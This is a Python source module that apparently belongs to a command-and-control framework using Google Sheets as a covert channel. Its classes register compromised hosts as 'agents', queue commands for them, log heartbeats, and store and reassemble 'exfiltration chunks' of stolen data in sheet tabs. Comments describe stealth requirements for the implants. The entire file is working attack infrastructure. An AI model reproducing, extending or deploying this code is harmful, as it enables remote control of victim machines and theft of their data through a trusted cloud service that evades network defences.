"""
Google Sheets manager with API access helpers
"""
import gspread
from google.oauth2 import service_account
from typing import Optional, List, Dict, Any

from .config import SCOPES, MASTER_COLUMNS, EXFIL_COLUMNS, TASK_COLUMNS, HEARTBEAT_COLUMNS, AGENT_TABS, DELEGATED_USER_EMAIL
from .utils import safe_sheet_access


# Global connection cache to avoid recreating connections
_connection_cache = {}


class SheetManager:
    """Base class for Google Sheets operations"""

    def __init__(self, credentials_path: str, delegated_user: str = None):
        """
        Initialize with service account credentials

        Args:
            credentials_path: Path to service account JSON
            delegated_user: Email to impersonate (for domain-wide delegation)
                           If None, uses DELEGATED_USER_EMAIL from config
        """
        self.credentials_path = credentials_path
        self.delegated_user = delegated_user or DELEGATED_USER_EMAIL
        self.client = None
        self._connect()

    def _connect(self):
        """Establish connection to Google Sheets API (with caching)"""
        global _connection_cache

        # Determine if this is a C2 or agent based on credentials path
        # C2 uses c2_service_account.json, Agents use agent_service_account.json
        is_c2 = 'c2_service_account' in self.credentials_path or 'C2_CREDENTIALS' in str(self.credentials_path)
        is_agent = 'agent_service_account' in self.credentials_path or 'AGENT_CREDENTIALS' in str(self.credentials_path)

        # Agents should NEVER use OAuth (stealth requirement)
        # Only C2 server should use OAuth
        use_oauth = is_c2 and not is_agent

        # Create cache key based on credential type
        if use_oauth:
            cache_key = "oauth_user"
        else:
            cache_key = f"service_account_{self.credentials_path}"

        # Check if we have a cached connection
        if cache_key in _connection_cache:
            self.client = _connection_cache[cache_key]
            # Verify connection is still valid
            try:
                if self.client:
                    return  # Connection cached and valid
            except:
                # Cache is stale, remove it
                del _connection_cache[cache_key]

        try:
            # C2 Server: Try OAuth user credentials first (if available)
            if use_oauth:
                from pathlib import Path
                user_token_path = Path(__file__).parent.parent / 'keys' / 'user_token.pickle'

                if user_token_path.exists():
                    print("[*] Using OAuth user credentials (C2)...")
                    import pickle
                    with open(user_token_path, 'rb') as token:
                        creds = pickle.load(token)

                    # Refresh if needed
                    if creds.expired and creds.refresh_token:
                        from google.auth.transport.requests import Request
                        creds.refresh(Request())
                        # Save refreshed token
                        with open(user_token_path, 'wb') as token:
                            pickle.dump(creds, token)

                    self.client = gspread.authorize(creds)

                    # Cache the connection for reuse
                    _connection_cache[cache_key] = self.client

                    print(f"[+] Connected to Google Sheets API (OAuth user)")
                    return

            # Agent or C2 fallback: Use service account
            if is_agent:
                print("[*] Using service account credentials (Agent - stealth mode)...")
            else:
                print("[*] Using service account credentials (C2)...")

            creds = service_account.Credentials.from_service_account_file(
                self.credentials_path,
                scopes=SCOPES
            )

            # Use domain-wide delegation if user email provided
            if self.delegated_user:
                creds = creds.with_subject(self.delegated_user)
                print(f"[+] Connected to Google Sheets API (acting as {self.delegated_user})")
            else:
                if is_agent:
                    print(f"[+] Connected to Google Sheets API (Agent service account)")
                else:
                    print(f"[+] Connected to Google Sheets API (C2 service account)")

            self.client = gspread.authorize(creds)

            # Cache the service account connection too
            _connection_cache[cache_key] = self.client

        except Exception as e:
            print(f"[!] Failed to connect to Google Sheets API: {e}")
            if "subject claim" in str(e).lower() or "unauthorized_client" in str(e).lower():
                print(f"[!] Domain-wide delegation may not be enabled")
                print(f"[!] Run: python3 setup_oauth.py (for OAuth alternative)")
                print(f"[!] See: docs/TROUBLESHOOTING.md for setup instructions")
            raise

    @safe_sheet_access
    def get_sheet(self, sheet_id: str):
        """Get sheet by ID"""
        return self.client.open_by_key(sheet_id)

    @safe_sheet_access
    def create_sheet(self, title: str):
        """Create new Google Sheet"""
        sheet = self.client.create(title)
        return sheet.id

    @safe_sheet_access
    def get_worksheet(self, sheet_id: str, tab_name: str):
        """Get specific worksheet tab"""
        sheet = self.get_sheet(sheet_id)
        try:
            return sheet.worksheet(tab_name)
        except gspread.exceptions.WorksheetNotFound:
            return None

    @safe_sheet_access
    def create_worksheet(self, sheet_id: str, tab_name: str, rows: int = 1000, cols: int = 20):
        """Create new worksheet tab"""
        sheet = self.get_sheet(sheet_id)
        return sheet.add_worksheet(title=tab_name, rows=rows, cols=cols)

    @safe_sheet_access
    def get_all_records(self, sheet_id: str, tab_name: str) -> List[Dict[str, Any]]:
        """Get all records from a worksheet"""
        worksheet = self.get_worksheet(sheet_id, tab_name)
        if not worksheet:
            return []
        return worksheet.get_all_records()

    @safe_sheet_access
    def append_row(self, sheet_id: str, tab_name: str, row_data: List[Any]):
        """Append a row to worksheet"""
        worksheet = self.get_worksheet(sheet_id, tab_name)
        if not worksheet:
            raise ValueError(f"Worksheet {tab_name} not found")
        worksheet.append_row(row_data)

    @safe_sheet_access
    def update_cell(self, sheet_id: str, tab_name: str, row: int, col: int, value: Any):
        """Update a specific cell"""
        worksheet = self.get_worksheet(sheet_id, tab_name)
        if not worksheet:
            raise ValueError(f"Worksheet {tab_name} not found")
        worksheet.update_cell(row, col, value)

    @safe_sheet_access
    def share_sheet(self, sheet_id: str, email: str, role: str = 'writer', notify: bool = False):
        """
        Share sheet with email address

        Args:
            sheet_id: Sheet to share
            email: Email address (user or service account)
            role: 'reader', 'writer', or 'owner'
            notify: Send email notification (False for service accounts)
        """
        sheet = self.get_sheet(sheet_id)
        sheet.share(email, perm_type='user', role=role, notify=notify)
        print(f"[+] Shared sheet {sheet_id[:8]}... with {email} ({role})")


class MasterSheetManager(SheetManager):
    """Manager for master registration sheet"""

    def __init__(self, credentials_path: str, master_sheet_id: str):
        super().__init__(credentials_path)
        self.master_sheet_id = master_sheet_id
        self.worksheet_name = None  # Will be set in _ensure_master_sheet
        self._ensure_master_sheet()

    def _ensure_master_sheet(self):
        """Ensure master sheet exists with proper headers"""
        try:
            sheet = self.get_sheet(self.master_sheet_id)
            worksheet = sheet.sheet1

            # Store the actual worksheet name (might not be "Sheet1")
            self.worksheet_name = worksheet.title

            # Check if headers exist
            first_row = worksheet.row_values(1)
            if not first_row or first_row != MASTER_COLUMNS:
                # Set headers
                worksheet.clear()
                worksheet.append_row(MASTER_COLUMNS)
                print(f"[+] Master sheet headers initialized")
        except Exception as e:
            print(f"[!] Error ensuring master sheet: {e}")
            raise

    def register_agent(self, agent_id: str, sa_email: str, sheet_id: Optional[str], hostname: str, os_info: str, first_seen: str, last_beacon: str, status: str = 'pending'):
        """
        Register new agent in master sheet

        Args:
            agent_id: Unique agent identifier
            sa_email: Agent's service account email (for sheet sharing)
            sheet_id: Agent's sheet ID (None if pending C2 assignment)
            hostname: Agent hostname
            os_info: Operating system info
            first_seen: First registration timestamp
            last_beacon: Last heartbeat timestamp
            status: pending, registered, active, etc.
        """
        # New column order: Agent_ID, SA_Email, Sheet_ID, Hostname, OS, First_Seen, Last_Beacon, Status
        row_data = [agent_id, sa_email, sheet_id or '', hostname, os_info, first_seen, last_beacon, status]
        self.append_row(self.master_sheet_id, self.worksheet_name, row_data)
        print(f"[+] Agent {agent_id[:8]}... registered in master sheet (status: {status})")

    def get_all_agents(self) -> List[Dict[str, Any]]:
        """Get all registered agents"""
        return self.get_all_records(self.master_sheet_id, self.worksheet_name)

    def get_agent_sheet_id(self, agent_id: str) -> Optional[str]:
        """
        Get assigned sheet ID for an agent

        Args:
            agent_id: Agent identifier

        Returns:
            Sheet ID if assigned, None if still pending
        """
        records = self.get_all_agents()
        for record in records:
            if record.get('Agent_ID') == agent_id:
                sheet_id = record.get('Sheet_ID', '').strip()
                return sheet_id if sheet_id else None
        return None

    def get_pending_registrations(self) -> List[Dict[str, Any]]:
        """
        Get all agents with status='pending' (waiting for C2 to assign sheets)

        Returns:
            List of agent records that need sheet provisioning
        """
        records = self.get_all_agents()
        return [r for r in records if r.get('Status') == 'pending']

    def update_agent_sheet_id(self, agent_id: str, sheet_id: str, status: str = 'registered'):
        """
        Update agent's sheet_id and status (called by C2 after provisioning)

        Args:
            agent_id: Agent identifier
            sheet_id: Newly created sheet ID
            status: New status (default: 'registered')
        """
        records = self.get_all_agents()
        for idx, record in enumerate(records, start=2):  # Start at 2 (1 is header)
            if record.get('Agent_ID') == agent_id:
                # Column 3 = Sheet_ID, Column 8 = Status
                self.update_cell(self.master_sheet_id, self.worksheet_name, idx, 3, sheet_id)
                self.update_cell(self.master_sheet_id, self.worksheet_name, idx, 8, status)
                print(f"[+] Updated agent {agent_id[:8]}... with sheet {sheet_id[:8]}... (status: {status})")
                break

    def update_agent_beacon(self, agent_id: str, timestamp: str):
        """Update last beacon time for an agent"""
        records = self.get_all_agents()
        for idx, record in enumerate(records, start=2):  # Start at 2 (1 is header)
            if record.get('Agent_ID') == agent_id:
                self.update_cell(self.master_sheet_id, self.worksheet_name, idx, 6, timestamp)  # Column 6 = Last_Beacon
                break

    def update_agent_status(self, agent_id: str, status: str):
        """Update agent status"""
        records = self.get_all_agents()
        for idx, record in enumerate(records, start=2):
            if record.get('Agent_ID') == agent_id:
                self.update_cell(self.master_sheet_id, self.worksheet_name, idx, 7, status)  # Column 7 = Status
                break


class AgentSheetManager(SheetManager):
    """Manager for per-agent sheets"""

    def __init__(self, credentials_path: str, agent_sheet_id: str):
        super().__init__(credentials_path)
        self.agent_sheet_id = agent_sheet_id

    def initialize_agent_sheet(self):
        """Create all necessary tabs with headers"""
        # Create Exfiltration tab
        exfil_ws = self.get_worksheet(self.agent_sheet_id, AGENT_TABS['EXFIL'])
        if not exfil_ws:
            exfil_ws = self.create_worksheet(self.agent_sheet_id, AGENT_TABS['EXFIL'])
        exfil_ws.clear()
        exfil_ws.append_row(EXFIL_COLUMNS)

        # Create Tasks tab
        task_ws = self.get_worksheet(self.agent_sheet_id, AGENT_TABS['TASKS'])
        if not task_ws:
            task_ws = self.create_worksheet(self.agent_sheet_id, AGENT_TABS['TASKS'])
        task_ws.clear()
        task_ws.append_row(TASK_COLUMNS)

        # Create Heartbeat tab
        hb_ws = self.get_worksheet(self.agent_sheet_id, AGENT_TABS['HEARTBEAT'])
        if not hb_ws:
            hb_ws = self.create_worksheet(self.agent_sheet_id, AGENT_TABS['HEARTBEAT'])
        hb_ws.clear()
        hb_ws.append_row(HEARTBEAT_COLUMNS)

        print(f"[+] Agent sheet {self.agent_sheet_id} initialized")

    def write_exfil_chunk(self, timestamp: str, session_id: str, chunk_index: int,
                         total_chunks: int, payload: str, data_type: str):
        """Write exfiltration chunk to sheet"""
        row_data = [timestamp, session_id, chunk_index, total_chunks, payload, data_type]
        self.append_row(self.agent_sheet_id, AGENT_TABS['EXFIL'], row_data)

    def get_exfil_data(self) -> List[Dict[str, Any]]:
        """Get all exfiltration data"""
        return self.get_all_records(self.agent_sheet_id, AGENT_TABS['EXFIL'])

    def get_pending_tasks(self) -> List[Dict[str, Any]]:
        """Get all pending tasks"""
        tasks = self.get_all_records(self.agent_sheet_id, AGENT_TABS['TASKS'])
        return [t for t in tasks if t.get('Status') == 'pending']

    def update_task_status(self, task_id: str, status: str, timestamp: str, result: str = ''):
        """Update task status"""
        tasks = self.get_all_records(self.agent_sheet_id, AGENT_TABS['TASKS'])
        for idx, task in enumerate(tasks, start=2):
            if task.get('Task_ID') == task_id:
                worksheet = self.get_worksheet(self.agent_sheet_id, AGENT_TABS['TASKS'])
                worksheet.update_cell(idx, 4, status)  # Column 4 = Status
                worksheet.update_cell(idx, 6, timestamp)  # Column 6 = Updated
                if result:
                    worksheet.update_cell(idx, 7, result)  # Column 7 = Result
                break

    def create_task(self, task_id: str, command: str, args: str, timestamp: str):
        """Create new task for agent"""
        row_data = [task_id, command, args, 'pending', timestamp, timestamp, '']
        self.append_row(self.agent_sheet_id, AGENT_TABS['TASKS'], row_data)

    def write_heartbeat(self, timestamp: str, status: str, cpu: float, memory: float, network: bool):
        """Write heartbeat data"""
        row_data = [timestamp, status, cpu, memory, network]
        self.append_row(self.agent_sheet_id, AGENT_TABS['HEARTBEAT'], row_data)

    def send_heartbeat(self):
        """
        Send a simple heartbeat (for testing sheet access during registration)
        Alias for write_heartbeat with minimal data
        """
        from common.utils import get_timestamp
        self.write_heartbeat(
            timestamp=get_timestamp(),
            status='checking',
            cpu=0.0,
            memory=0.0,
            network=True
        )

    def get_heartbeats(self, limit: int = 10) -> List[Dict[str, Any]]:
        """Get recent heartbeats"""
        heartbeats = self.get_all_records(self.agent_sheet_id, AGENT_TABS['HEARTBEAT'])
        return heartbeats[-limit:] if len(heartbeats) > limit else heartbeats

    def get_data_chunks(self, session_id: str) -> List[Dict[str, Any]]:
        """
        Get all data chunks for a specific session ID
        Used for payload delivery and file reconstruction

        Args:
            session_id: Unique session identifier

        Returns:
            List of chunk dictionaries matching the session_id
        """
        all_data = self.get_exfil_data()
        # Filter chunks for this session
        session_chunks = [chunk for chunk in all_data if chunk.get('Session_ID') == session_id]
        return session_chunks

    def get_all_tasks(self) -> List[Dict[str, Any]]:
        """Get all tasks (not just pending)"""
        return self.get_all_records(self.agent_sheet_id, AGENT_TABS['TASKS'])
